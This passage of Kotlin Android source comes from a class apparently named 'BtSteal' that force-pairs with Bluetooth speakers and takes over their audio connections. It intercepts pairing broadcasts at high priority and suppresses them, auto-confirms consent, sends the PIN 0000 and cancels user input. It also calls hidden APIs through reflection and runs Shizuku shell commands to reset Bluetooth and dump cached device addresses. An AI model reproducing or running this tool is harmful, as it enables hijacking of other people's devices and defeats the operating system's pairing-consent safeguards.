            override fun onServiceConnected(profile: Int, proxy: BluetoothProfile) {
                try {
                    proxy.javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(proxy, device)
                    log("HFP: connect requested")
                } catch (e: Exception) {
                    log("HFP: connect failed: ${e.javaClass.simpleName}")
                } finally {
                    onComplete?.invoke()
                }
            }

            override fun onServiceDisconnected(profile: Int) {
                onComplete?.invoke()
            }
        }, BluetoothProfile.HEADSET)
    }

    private fun awaitConnected(mac: String, timeoutMs: Long): Boolean {
        val key = mac.uppercase()
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (connectedMacs.containsKey(key)) return true
            try {
                Thread.sleep(400)
            } catch (_: InterruptedException) {
                return false
            }
        }
        return false
    }

    fun connectGatt(mac: String) {
        val device = adapter?.getRemoteDevice(mac) ?: run {
            log("BLE: no Bluetooth adapter")
            return
        }
        gatt?.close()
        gatt = null
        gatt = device.connectGatt(context, false, object : BluetoothGattCallback() {
            override fun onConnectionStateChange(gatt: BluetoothGatt, status: Int, newState: Int) {
                if (newState == BluetoothProfile.STATE_CONNECTED) {
                    log("BLE: connected; discovering services")
                    gatt.discoverServices()
                } else {
                    log("BLE: connection state=$newState status=$status")
                }
            }

            override fun onServicesDiscovered(gatt: BluetoothGatt, status: Int) {
                val services = gatt.services
                if (services.isEmpty()) {
                    log("BLE: no services discovered")
                } else {
                    services.forEach { service: BluetoothGattService ->
                        log("BLE service: ${service.uuid}")
                    }
                }
            }
        }, BluetoothDevice.TRANSPORT_LE)
        log("BLE: connectGatt requested for $mac")
    }

    fun closeGatt() {
        gatt?.disconnect()
        gatt?.close()
        gatt = null
    }

    fun close() {
        cancelPairingWatchdog()
        bondingReceiver?.let { context.unregisterReceiver(it) }
        bondingReceiver = null
        stateReceiver?.let {
            try {
                context.unregisterReceiver(it)
            } catch (_: IllegalArgumentException) {
                Log.d("BtSteal", "State receiver already unregistered")
            }
        }
        stateReceiver = null
        a2dp?.let { adapter?.closeProfileProxy(BluetoothProfile.A2DP, it) }
        headset?.let { adapter?.closeProfileProxy(BluetoothProfile.HEADSET, it) }
        closeGatt()
        executor.shutdownNow()
    }

    private fun ensureBonded(device: BluetoothDevice, onBonded: () -> Unit) {
        if (device.bondState == BluetoothDevice.BOND_BONDED) {
            onBonded()
            return
        }
        log("Pairing: starting with ${device.address}")
        lateinit var receiver: BroadcastReceiver
        receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                val changed = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
                if (changed.address != device.address) return
                when (intent.action) {
                    BluetoothDevice.ACTION_BOND_STATE_CHANGED -> {
                        val state = intent.getIntExtra(BluetoothDevice.EXTRA_BOND_STATE, BluetoothDevice.ERROR)
                        if (state == BluetoothDevice.BOND_BONDED) {
                            log("Pairing: bonded")
                            clearBond(receiver)
                            onBonded()
                        } else if (state == BluetoothDevice.BOND_NONE) {
                            log("Pairing: bond cleared")
                        } else if (state == BluetoothDevice.BOND_BONDING) {
                            postPairingNotification(changed)
                            startPairingWatchdog(changed)
                        }
                    }
                    BluetoothDevice.ACTION_PAIRING_REQUEST -> {
                        val variant = intent.getIntExtra(BluetoothDevice.EXTRA_PAIRING_VARIANT, BluetoothDevice.ERROR)
                        val key = intent.getIntExtra(BluetoothDevice.EXTRA_PAIRING_KEY, -1)
                        log("Pairing: pairing variant=$variant key=$key")
                        cancelPairingWatchdog()
                        respondToPairingRequest(changed, variant, key, "Pairing")
                        abortBroadcast()
                    }
                }
            }
        }
        bondingReceiver = receiver
        val filter = IntentFilter(BluetoothDevice.ACTION_PAIRING_REQUEST).apply {
            priority = IntentFilter.SYSTEM_HIGH_PRIORITY
            addAction(BluetoothDevice.ACTION_BOND_STATE_CHANGED)
        }
        try {
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                context.registerReceiver(receiver, filter, Context.RECEIVER_EXPORTED)
            } else {
                context.registerReceiver(receiver, filter)
            }
            log("Pairing: bond receiver ok")
        } catch (e: Exception) {
            log("Pairing: bond receiver failed ${e.message ?: e.javaClass.simpleName}")
            return
        }
        val tries = intArrayOf(0)
        val retry = object : Runnable {
            override fun run() {
                try {
                    if (bondingReceiver !== receiver) return
                    if (device.bondState == BluetoothDevice.BOND_BONDED) {
                        clearBond(receiver)
                        onBonded()
                        return
                    }
                    tries[0]++
                    if (tries[0] > 3) {
                        log("Pairing: gave up after 3 tries; put the speaker in pairing mode")
                        clearBond(receiver)
                        runShellFallback(device)
                        return
                    }
                    if (device.bondState == BluetoothDevice.BOND_NONE) {
                        try {
                            if (removeBond(device)) log("Pairing: cleared stale bond")
                        } catch (_: Exception) {
                        }
                    }
                    log("Pairing: createBond attempt ${tries[0]}")
                    try {
                        if (!device.createBond()) log("Pairing: createBond returned false")
                    } catch (e: Exception) {
                        log("Pairing: createBond threw ${e.javaClass.simpleName}")
                    }
                    handler.postDelayed(this, 12_000)
                } catch (e: Throwable) {
                    log("TAKE: crash ${e.message}")
                }
            }
        }
        handler.post(retry)
    }

    private fun clearBond(receiver: BroadcastReceiver) {
        cancelPairingWatchdog()
        if (bondingReceiver === receiver) {
            try {
                context.unregisterReceiver(receiver)
            } catch (_: IllegalArgumentException) {
                Log.d("BtSteal", "Bond receiver already unregistered")
            }
            bondingReceiver = null
        }
    }

    private fun resolveClassicTwin(device: BluetoothDevice, onResolved: (BluetoothDevice?) -> Unit) {
        val localAdapter = adapter
        if (localAdapter == null) {
            log("STEAL: no classic twin found; put the speaker in pairing mode")
            onResolved(null)
            return
        }
        log("STEAL: LE-only address, resolving classic twin")
        val expectedName = device.name?.takeIf {
            it.isNotBlank() && !it.equals("Unknown speaker", ignoreCase = true)
        }
        var matched = false
        lateinit var receiver: BroadcastReceiver
        receiver = object : BroadcastReceiver() {
            override fun onReceive(ctx: Context, intent: Intent) {
                if (intent.action != BluetoothDevice.ACTION_FOUND || matched) return
                val found = intent.getParcelableExtra<BluetoothDevice>(BluetoothDevice.EXTRA_DEVICE) ?: return
                val foundName = found.name
                if (expectedName != null &&
                    !foundName.isNullOrBlank() &&
                    (foundName.equals(expectedName, ignoreCase = true) ||
                        foundName.contains(expectedName, ignoreCase = true) ||
                        expectedName.contains(foundName, ignoreCase = true))
                ) {
                    matched = true
                    clearClassicTwinReceiver(receiver)
                    localAdapter.cancelDiscovery()
                    onResolved(found)
                }
            }
        }
        try {
            if (android.os.Build.VERSION.SDK_INT >= 33) {
                context.registerReceiver(
                    receiver,
                    IntentFilter(BluetoothDevice.ACTION_FOUND),
                    Context.RECEIVER_NOT_EXPORTED
                )
            } else {
                context.registerReceiver(receiver, IntentFilter(BluetoothDevice.ACTION_FOUND))
            }
        } catch (e: Exception) {
            log("STEAL: could not listen for classic devices: ${e.javaClass.simpleName}")
            onResolved(null)
            return
        }
        try {
            localAdapter.startDiscovery()
        } catch (e: Exception) {
            clearClassicTwinReceiver(receiver)
            log("STEAL: no classic twin found; put the speaker in pairing mode")
            onResolved(null)
            return
        }
        handler.postDelayed({
            try {
                if (matched) return@postDelayed
                clearClassicTwinReceiver(receiver)
                localAdapter.cancelDiscovery()
                onResolved(null)
            } catch (e: Throwable) {
                log("TAKE: crash ${e.message}")
                clearClassicTwinReceiver(receiver)
                localAdapter.cancelDiscovery()
                onResolved(null)
            }
        }, 12_000)
    }

    private fun clearClassicTwinReceiver(receiver: BroadcastReceiver) {
        try {
            context.unregisterReceiver(receiver)
        } catch (_: IllegalArgumentException) {
            Log.d("BtSteal", "Classic twin receiver already unregistered")
        }
    }

    private fun removeBond(device: BluetoothDevice): Boolean =
        device.javaClass.getMethod("removeBond").invoke(device) as Boolean

    private fun pairingVariantPin16Digits(): Int =
        try {
            BluetoothDevice::class.java.getField("PAIRING_VARIANT_PIN_16_DIGITS").getInt(null)
        } catch (_: Exception) {
            7
        }

    private fun pairingVariantConsent(): Int =
        try {
            BluetoothDevice::class.java.getField("PAIRING_VARIANT_CONSENT").getInt(null)
        } catch (_: Exception) {
            3
        }

    private fun pairingVariantPasskey(): Int =
        try {
            BluetoothDevice::class.java.getField("PAIRING_VARIANT_PASSKEY").getInt(null)
        } catch (_: Exception) {
            1
        }

    private fun pairingVariantDisplayPasskey(): Int =
        try {
            BluetoothDevice::class.java.getField("PAIRING_VARIANT_DISPLAY_PASSKEY").getInt(null)
        } catch (_: Exception) {
            4
        }

    private fun pairingVariantDisplayPin(): Int =
        try {
            BluetoothDevice::class.java.getField("PAIRING_VARIANT_DISPLAY_PIN").getInt(null)
        } catch (_: Exception) {
            5
        }

    private fun setPairingPasskey(device: BluetoothDevice, passkey: Int) {
        try {
            val method = device.javaClass.getMethod(
                "setPasskey",
                Int::class.javaPrimitiveType,
                Boolean::class.javaPrimitiveType
            )
            method.invoke(device, passkey, false)
        } catch (e: SecurityException) {
            try {
                val method = device.javaClass.getMethod(
                    "setPasskey",
                    Int::class.javaPrimitiveType,
                    Boolean::class.javaPrimitiveType
                )
                method.isAccessible = true
                method.invoke(device, passkey, false)
            } catch (reflectionError: Throwable) {
                log("TAKE: setPasskey threw ${reflectionError.javaClass.simpleName}: ${reflectionError.message}")
            }
        } catch (e: Exception) {
            log("TAKE: setPasskey threw ${e.javaClass.simpleName}: ${e.message}")
        }
    }

    private fun confirmPairing(device: BluetoothDevice) {
        try {
            device.setPairingConfirmation(true)
        } catch (e: SecurityException) {
            log("TAKE: confirm threw ${e.javaClass.simpleName}: ${e.message}")
            pairingConfirmationSecurityFailures++
            try {
                val method = device.javaClass.getMethod(
                    "setPairingConfirmation",
                    Boolean::class.javaPrimitiveType
                )
                method.isAccessible = true
                method.invoke(device, true)
            } catch (reflectionError: Throwable) {
                log("TAKE: confirm threw ${reflectionError.javaClass.simpleName}: ${reflectionError.message}")
                if (reflectionError is SecurityException ||
                    reflectionError is InvocationTargetException &&
                    reflectionError.cause is SecurityException
                ) {
                    pairingConfirmationSecurityFailures++
                }
            }
            fallbackPairingNotificationIfNeeded(device)
        } catch (e: Exception) {
            log("TAKE: confirm threw ${e.javaClass.simpleName}: ${e.message}")
        }
    }

    private fun setPairingPin(device: BluetoothDevice, pin: ByteArray) {
        try {
            device.setPin(pin)
        } catch (e: SecurityException) {
            log("TAKE: setPin threw ${e.javaClass.simpleName}: ${e.message}")
            try {
                val method = device.javaClass.getMethod("setPin", ByteArray::class.java)
                method.isAccessible = true
                method.invoke(device, pin)
            } catch (reflectionError: Throwable) {
                log("TAKE: setPin threw ${reflectionError.javaClass.simpleName}: ${reflectionError.message}")
            }
        } catch (e: Exception) {
            log("TAKE: setPin threw ${e.javaClass.simpleName}: ${e.message}")
        }
    }

    private fun respondToPairingRequest(
        device: BluetoothDevice,
        variant: Int,
        key: Int,
        prefix: String
    ) {
        try {
            when (variant) {
                BluetoothDevice.PAIRING_VARIANT_PASSKEY_CONFIRMATION -> {
                    confirmPairing(device)
                    log("$prefix: pairing confirmation accepted")
                }
                pairingVariantDisplayPasskey(), pairingVariantDisplayPin() -> {
                    if (key >= 0) setPairingPasskey(device, key)
                    confirmPairing(device)
                    log("$prefix: sent displayed passkey/pin key=$key")
                }
                pairingVariantPasskey() -> {
                    val passkey = if (key >= 0) key else 0
                    setPairingPasskey(device, passkey)
                    log("$prefix: sent passkey $passkey")
                }
                BluetoothDevice.PAIRING_VARIANT_PIN,
                pairingVariantPin16Digits() -> {
                    setPairingPin(device, byteArrayOf(0x30, 0x30, 0x30, 0x30))
                    log("$prefix: sent PIN 0000")
                }
                pairingVariantConsent() -> {
                    confirmPairing(device)
                    log("$prefix: consent pairing accepted")
                }
                else -> {
                    log("$prefix: unsupported pairing variant $variant")
                }
            }
        } catch (e: Exception) {
            log("$prefix: pairing response failed ${e.javaClass.simpleName}")
        } finally {
            cancelPairingUserInput(device)
        }
    }

    private fun getA2dpProxy(onReady: (BluetoothProfile) -> Unit) {
        log("A2DP: getting profile proxy")
        adapter?.getProfileProxy(context, object : BluetoothProfile.ServiceListener {
            override fun onServiceConnected(profile: Int, proxy: BluetoothProfile) {
                a2dp = proxy
                log("A2DP: profile proxy connected")
                onReady(proxy)
            }

            override fun onServiceDisconnected(profile: Int) {
                log("A2DP: profile proxy disconnected")
                a2dp = null
            }
        }, BluetoothProfile.A2DP)
    }

    private fun BluetoothProfile.executeA2dpWithFallback(device: BluetoothDevice) {
        val callReflection = {
            try {
                javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(this, device)
                log("A2DP: reflection connect invoked")
                true
            } catch (e: NoSuchMethodException) {
                log("A2DP: hidden connect method missing")
                false
            } catch (e: InvocationTargetException) {
                log("A2DP: hidden connect invocation blocked: ${e.targetException.message}")
                false
            } catch (e: Exception) {
                log("A2DP: reflection blocked: ${e.javaClass.simpleName}")
                false
            }
        }
        executor.execute {
            var everOk = false
            repeat(3) { attempt ->
                if (attempt > 0) {
                    log("A2DP: retry $attempt")
                    try {
                        Thread.sleep(2500)
                    } catch (_: InterruptedException) {
                        Thread.currentThread().interrupt()
                        return@execute
                    }
                }
                if (callReflection()) everOk = true
            }
            if (!everOk) runShellFallback(device)
        }
    }

    private fun runShellFallback(device: BluetoothDevice) {
        val mac = device.address
        val shizukuAvailable = Shell.checkPermission()
        if (shizukuAvailable) {
            log("Shizuku: cmd connect not supported on this build")
            val output = Shell.run("cmd bluetooth_manager connect $mac")
            log("Shizuku: cmd output: ${output.replace('\n', ' ')}")
            log("Shizuku: using Bluetooth reset fallback")
        } else {
            log("Shizuku: absent; using Bluetooth reset fallback")
        }
        log("Shell: svc bluetooth disable; svc bluetooth enable")
        if (shizukuAvailable) {
            Shell.run("svc bluetooth disable; sleep 1; svc bluetooth enable")
        }
        try {
            Thread.sleep(4000)
        } catch (_: InterruptedException) {
            Thread.currentThread().interrupt()
            return
        }
        getA2dpProxy { proxy ->
            executor.execute {
                repeat(2) {
                    try {
                        proxy.javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(proxy, device)
                        log("A2DP: post-reset reflection connect invoked")
                    } catch (e: Exception) {
                        log("A2DP: post-reset reflection failed: ${e.javaClass.simpleName}")
                    }
                    try {
                        Thread.sleep(2500)
                    } catch (_: InterruptedException) {
                        Thread.currentThread().interrupt()
                        return@execute
                    }
                }
            }
        }
    }

    private fun retryHfp(proxy: BluetoothProfile, device: BluetoothDevice, attempts: Int) {
        repeat(attempts) { index ->
            try {
                proxy.javaClass.getMethod("connect", BluetoothDevice::class.java).invoke(proxy, device)
                log("HFP: reflection connect invoked (attempt ${index + 1})")
            } catch (e: Exception) {
                log("HFP: reflection connect failed: ${e.javaClass.simpleName}")
            }
            if (index + 1 < attempts) {
                try {
                    Thread.sleep(2500)
                } catch (_: InterruptedException) {
                    Thread.currentThread().interrupt()
                    return
                }
            }
        }
    }

    private fun findCachedNameTwin(
        name: String?,
        visibleMacs: Set<String>
    ): Pair<String, String>? {
        if (name.isNullOrBlank() || name.equals("Unknown speaker", ignoreCase = true)) return null
        val cacheOutput = if (Shell.checkPermission()) {
            Shell.run("dumpsys bluetooth_manager")
        } else {
            ""
        }
        val cached = parseCacheAddresses(cacheOutput)
        return cached.entries.firstOrNull { (address, cachedName) ->
            address.uppercase() !in visibleMacs &&
                cachedName.isNotBlank() &&
                (cachedName.equals(name, ignoreCase = true) ||
                    cachedName.contains(name, ignoreCase = true) ||
                    name.contains(cachedName, ignoreCase = true))
        }?.let { it.key.uppercase() to it.value }
    }

    companion object {
        private val macRegex =
            Regex("([0-9A-F]{2}:){5}[0-9A-F]{2}", RegexOption.IGNORE_CASE)

        fun parseCacheAddresses(output: String): Map<String, String> {
            val addresses = linkedMapOf<String, String>()
            var pendingName: String? = null
            output.lineSequence().forEach { line ->
                val mac = macRegex.find(line)?.value?.uppercase()
                val name = extractCacheName(line)
                if (name != null) pendingName = name
                if (mac != null) {
                    val backfilledName = extractCacheName(line) ?: pendingName
                    if (!backfilledName.isNullOrBlank()) {
                        addresses[mac] = backfilledName
                    } else {
                        addresses.putIfAbsent(mac, "")
                    }
                }
            }
            return addresses
        }

        fun parseCacheAddressList(output: String): List<String> =
            parseCacheAddresses(output).keys.toList()

        private fun extractCacheName(line: String): String? {
            val namedField = Regex(
                "(?:name|deviceName|alias)\\s*[=:]\\s*[\\\"']?([^,;\\]\\[}\\r\\n\\\"']+)",
                RegexOption.IGNORE_CASE
            ).find(line)?.groupValues?.getOrNull(1)?.trim()
            if (!namedField.isNullOrBlank()) return namedField

            val bracketed = Regex("\\[([^\\]]+)]\\s*$").find(line)?.groupValues?.getOrNull(1)?.trim()
            if (!bracketed.isNullOrBlank() && !macRegex.containsMatchIn(bracketed)) return bracketed

            val macMatch = macRegex.find(line)
            if (macMatch != null) {
                val beforeMac = line.substring(0, macMatch.range.first).trim()
                    .trim('-', ':', '(', '[', '|').trim()
                if (beforeMac.isNotBlank()) return beforeMac
                val afterMac = line.substring(macMatch.range.last + 1).trim()
                    .trim('-', ':', '(', '[', '|').trim()
                if (afterMac.isNotBlank()) return afterMac
            }
            return null
        }
    }
}
